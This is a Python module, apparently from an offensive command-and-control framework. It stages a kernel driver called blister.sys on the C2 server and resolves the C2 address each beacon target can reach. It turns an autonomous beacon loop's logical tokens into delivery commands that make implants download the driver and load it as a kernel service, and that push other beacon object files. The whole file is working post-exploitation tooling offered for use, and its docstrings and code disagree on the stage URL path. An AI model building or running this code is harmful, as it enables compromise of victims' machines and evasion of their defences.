"""Blister driver staging and beacon command materialization.

The driver port lives under ``external/.exploit/blister`` and the loader BOF is
declared in ``bofs/blister_loader.yaml``. This module owns the bridge between
the autonomous beacon loop and those artefacts: it stages the ``.sys`` where
the C2 ``/s/blister.sys`` route can serve it, resolves the C2 address reachable
from the beacon target (including the WinBox relay), and turns logical loop
commands such as ``bof:probofs_sudo`` / ``blister:load`` into real ``bof:``
delivery commands.
"""

from __future__ import annotations

import ipaddress
import logging
import os
import shutil
from pathlib import Path
from typing import Any

from core.network import is_unspecified_bind
from modules.beacon_config_builder import sanitize_client_id
from modules.beacon_history import BeaconHistoryConfig, read_records

log = logging.getLogger("blister_support")

BLISTER_DRIVER_NAME = "blister.sys"
BLISTER_SERVICE_NAME = "blister"
BLISTER_BOF_NAME = "blister_loader"
BLISTER_STAGE_URL_PATH = "/bof/blister.sys"
DEFAULT_BLISTER_MODE = "load"


def driver_path(external_root: Path | str | None = None) -> Path | None:
    """Locate the compiled Blister driver binary.

    Args:
        external_root: Optional root override (defaults to
            ``external/.exploit``).

    Returns:
        Path to ``blister.sys`` when present, else None.
    """
    env_path = str(os.environ.get("BLISTER_SYS", "") or "").strip()
    candidates: list[Path] = []
    if env_path:
        candidates.append(Path(env_path))
    root = Path(external_root) if external_root is not None else Path("external/.exploit")
    candidates.extend(
        [
            root / "blister" / BLISTER_DRIVER_NAME,
            Path("sessions") / BLISTER_DRIVER_NAME,
        ]
    )
    for candidate in candidates:
        if candidate.is_file():
            return candidate
    return None


def stage_driver(
    sessions_dir: Path | str = "sessions",
    external_root: Path | str | None = None,
) -> Path | None:
    """Copy the compiled driver to the C2 implant-stage directory.

    The C2 serves fixed stage files directly from ``sessions/``. Copying the
    driver there makes ``/s/blister.sys`` available to the loader BOF.

    Args:
        sessions_dir: Sessions directory served by the C2.
        external_root: Optional external exploit root override.

    Returns:
        The staged path, or None when no compiled driver exists.
    """
    source = driver_path(external_root)
    if source is None:
        return None
    sessions = Path(sessions_dir)
    try:
        sessions.mkdir(parents=True, exist_ok=True)
        target = sessions / BLISTER_DRIVER_NAME
        if source.resolve() != target.resolve():
            shutil.copy2(source, target)
        bof_stage = sessions / "temp_uploads" / "bofs" / BLISTER_DRIVER_NAME
        bof_stage.parent.mkdir(parents=True, exist_ok=True)
        if source.resolve() != bof_stage.resolve():
            shutil.copy2(source, bof_stage)
        return target
    except OSError as exc:
        log.warning("blister driver staging failed: %s", exc)
        return None


def _first_ipv4(value: object) -> str:
    for token in str(value or "").replace(";", ",").split(","):
        text = token.strip()
        try:
            address = ipaddress.ip_address(text)
        except ValueError:
            continue
        if address.version == 4:
            return str(address)
    return ""


def target_ip_for_beacon(
    client_id: str,
    sessions_dir: Path | str = "sessions",
    payload: dict[str, Any] | None = None,
) -> str:
    """Return the target IPv4 for a beacon from history or payload fallback.

    Args:
        client_id: Beacon client id.
        sessions_dir: Sessions directory holding records.
        payload: Optional payload mapping used as a fallback for ``rhost``.

    Returns:
        IPv4 string, or an empty string when unavailable.
    """
    safe_id = sanitize_client_id(client_id)
    history_cfg = BeaconHistoryConfig(base_dir=Path(sessions_dir).parent)
    try:
        rows = read_records(safe_id, config=history_cfg) if safe_id else []
    except Exception:
        rows = []
    for row in reversed(rows):
        ip = _first_ipv4(row.get("ips", ""))
        if ip:
            return ip
    if payload:
        for key in ("rhost", "rhost_ip", "target"):
            ip = _first_ipv4(payload.get(key, ""))
            if ip:
                return ip
    return ""


def _channel_for_target(
    payload: dict[str, Any],
    target_ip: str,
) -> tuple[str, str, str]:
    data = dict(payload or {})
    machine = None
    try:
        from modules import edr_targets

        machine, _error = edr_targets.resolve_machine(target_ip, data)
        if machine is not None:
            data = edr_targets.prepare_payload_for_machine(machine, data)
    except Exception:
        machine = None
    host = str(data.get("c2_bind_address", "") or "").strip()
    if is_unspecified_bind(host):
        host = str(data.get("lhost", "") or "").strip()
    if is_unspecified_bind(host):
        host = "127.0.0.1"
    return (
        host,
        str(data.get("c2_port", 4444) or 4444),
        str(data.get("http_port", 8080) or 8080),
    )


def bof_command_for(
    bof_name: str,
    client_id: str,
    *,
    args: list[str] | None = None,
    payload: dict[str, Any] | None = None,
    sessions_dir: Path | str = "sessions",
    target_ip: str = "",
) -> str:
    """Stage one BOF and build its target-reachable delivery command.

    Args:
        bof_name: Catalog BOF name.
        client_id: Beacon client id.
        args: Optional BOF argument list joined by the delivery layer.
        payload: Payload mapping; required for target/channel resolution.
        sessions_dir: Sessions directory for staging.
        target_ip: Optional target IPv4 override.

    Returns:
        ``bof:<url> [args]`` command, or an empty string on staging failure.

    Raises:
        ValueError: When the delivery command cannot be built safely.
    """
    from modules.bof_delivery import BofDeliveryConfig, delivery_command, stage_bof

    data = dict(payload or {})
    sessions = Path(sessions_dir)
    cfg = BofDeliveryConfig(sessions_dir=str(sessions))
    staged = stage_bof(bof_name, cfg)
    if staged is None:
        return ""
    target = target_ip or target_ip_for_beacon(client_id, sessions, data)
    host, c2_port, _http_port = _channel_for_target(data, target)
    c2_url = f"https://{host}:{c2_port}"
    return delivery_command(bof_name, c2_url, args=args)


def blister_command_for(
    client_id: str,
    mode: str = DEFAULT_BLISTER_MODE,
    *,
    payload: dict[str, Any] | None = None,
    sessions_dir: Path | str = "sessions",
    target_ip: str = "",
    service_name: str = BLISTER_SERVICE_NAME,
) -> str:
    """Build the Blister loader BOF command for a beacon target.

    Args:
        client_id: Beacon client id.
        mode: ``load``, ``status``, ``stop`` or ``unload``.
        payload: Payload mapping for reachable C2/HTTP endpoints.
        sessions_dir: Sessions directory for BOF/driver staging.
        target_ip: Optional target IPv4 override.
        service_name: Kernel service name registered by the loader.

    Returns:
        Delivery command, or an empty string when staging fails.
    """
    data = dict(payload or {})
    sessions = Path(sessions_dir)
    target = target_ip or target_ip_for_beacon(client_id, sessions, data)
    host, _c2_port, http_port = _channel_for_target(data, target)
    if mode == DEFAULT_BLISTER_MODE:
        if stage_driver(sessions) is None:
            log.warning("blister driver not staged; build external/.exploit/blister/blister.sys first")
            return ""
        args = [f"http://{host}:{http_port}{BLISTER_STAGE_URL_PATH}", service_name]
    else:
        args = [mode, service_name]
    return bof_command_for(
        BLISTER_BOF_NAME,
        client_id,
        args=args,
        payload=data,
        sessions_dir=sessions,
        target_ip=target,
    )


def materialize_command(
    command: str,
    client_id: str,
    *,
    payload: dict[str, Any] | None = None,
    sessions_dir: Path | str = "sessions",
    records: list[dict[str, Any]] | None = None,
) -> str:
    """Turn a logical BOF/Blister loop token into a real delivery command.

    Args:
        command: Candidate loop command (``bof:<name>`` or ``blister:<mode>``).
        client_id: Beacon client id.
        payload: Payload mapping for endpoint resolution.
        sessions_dir: Sessions directory for staging and history lookup.
        records: Optional beacon history rows for target IP resolution.

    Returns:
        The original command when it is already a delivery command or ordinary
        capability token; an empty string when staging failed.
    """
    text = str(command or "").strip()
    if not text:
        return ""
    target = ""
    if records:
        for row in reversed(records):
            target = _first_ipv4(row.get("ips", ""))
            if target:
                break
    if text.startswith("bof:"):
        payload_part = text[4:].strip()
        if "://" in payload_part or not payload_part:
            return text
        pieces = payload_part.split(None, 1)
        name = pieces[0].strip()
        args_part = pieces[1].strip() if len(pieces) > 1 else ""
        args = [item.strip() for item in args_part.split(",") if item.strip()]
        return bof_command_for(
            name,
            client_id,
            args=args or None,
            payload=payload,
            sessions_dir=sessions_dir,
            target_ip=target,
        )
    if text.startswith("blister:"):
        mode = text.split(":", 1)[1].strip().lower() or DEFAULT_BLISTER_MODE
        if mode not in ("load", "status", "stop", "unload"):
            return ""
        return blister_command_for(
            client_id,
            mode,
            payload=payload,
            sessions_dir=sessions_dir,
            target_ip=target,
        )
    return text


def logical_command_seen(command: str, records: list[dict[str, Any]]) -> bool:
    """Return True when beacon history already contains a logical command.

    Args:
        command: Logical command from the planner (e.g. ``bof:probofs_sudo``
            or ``blister:load``).
        records: Beacon history records.

    Returns:
        True when a matching executed command appears in history.
    """
    text = str(command or "").strip()
    if not text:
        return False
    seen = [str(row.get("command", "") or "").strip() for row in records or () if isinstance(row, dict)]
    if any(entry == text for entry in seen):
        return True
    if text.startswith("bof:") and "://" not in text[4:]:
        name = text[4:].split(None, 1)[0].strip()
        marker = f"/bof/{name}"
        return any(entry.startswith("bof:") and marker in entry for entry in seen)
    if text.startswith("blister:"):
        marker = f"/bof/{BLISTER_BOF_NAME}"
        return any(entry.startswith("bof:") and marker in entry for entry in seen)
    return False


__all__ = [
    "BLISTER_BOF_NAME",
    "BLISTER_DRIVER_NAME",
    "BLISTER_SERVICE_NAME",
    "bof_command_for",
    "blister_command_for",
    "driver_path",
    "logical_command_seen",
    "materialize_command",
    "stage_driver",
    "target_ip_for_beacon",
]
